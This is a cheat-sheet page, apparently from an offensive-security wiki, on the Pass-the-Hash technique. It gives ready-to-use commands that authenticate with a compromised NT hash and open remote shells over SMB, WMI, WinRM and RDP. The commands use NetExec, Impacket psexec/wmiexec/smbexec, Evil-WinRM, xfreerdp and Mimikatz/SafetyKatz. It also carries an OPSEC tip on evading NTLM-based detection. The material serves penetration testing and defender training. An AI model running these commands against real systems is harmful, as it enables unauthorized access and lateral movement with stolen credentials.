# Pass-the-Hash (PtH)

Authenticate over NTLM-supporting protocols (SMB, WMI, WinRM, MSSQL, RDP Restricted Admin) using a user's **NT hash** directly—no plaintext password needed.

---

## Prerequisites
- Compromised NT hash (`<NTLM_HASH>`).
- Target account is **not** in the `Protected Users` group (which disables NTLM).
- For local accounts other than RID 500 `Administrator`, UAC remote restrictions (`LocalAccountTokenFilterPolicy = 0`) may block non-RID-500 PtH over SMB.

{% tabs %}
{% tab title="Linux (NetExec / Impacket / Evil-WinRM)" %}
```bash
# NetExec SMB / WinRM
nxc smb <TARGET_IP> -u '<USER>' -H '<NTLM_HASH>' -d <DOMAIN> -x "whoami"
nxc winrm <TARGET_IP> -u '<USER>' -H '<NTLM_HASH>' -d <DOMAIN> -x "whoami"

# Impacket interactive shells
impacket-psexec <DOMAIN>/<USER>@<TARGET> -hashes :<NTLM_HASH>
impacket-wmiexec <DOMAIN>/<USER>@<TARGET> -hashes :<NTLM_HASH>
impacket-smbexec <DOMAIN>/<USER>@<TARGET> -hashes :<NTLM_HASH>

# Evil-WinRM
evil-winrm -i <TARGET_IP> -u '<USER>' -H '<NTLM_HASH>'

# RDP Restricted Admin Mode
xfreerdp /v:<TARGET_IP> /u:<USER> /d:<DOMAIN_SHORT> /pth:<NTLM_HASH>
```
{% endtab %}
{% tab title="Windows (Mimikatz / SafetyKatz)" %}
```text
# Spawns a NetOnly process with NTLM hash (note: Prefer OPtH with AES256 in Kerberos envs)
sekurlsa::pth /user:<USER> /domain:<DOMAIN> /ntlm:<NTLM_HASH> /run:cmd.exe
```
```cmd
SafetyKatz.exe "sekurlsa::pth /user:<USER> /domain:<DOMAIN> /ntlm:<NTLM_HASH> /run:cmd.exe" "exit"
```
{% endtab %}
{% endtabs %}

{% hint style="warning" %}
**OPSEC:** Pure NTLM `sekurlsa::pth` with `/ntlm` still uses NTLM if you don't request a Kerberos TGT. In AD environments, prefer [Overpass-the-Hash (OPtH)](overpass-the-hash.md) with an AES-256 key.
{% endhint %}

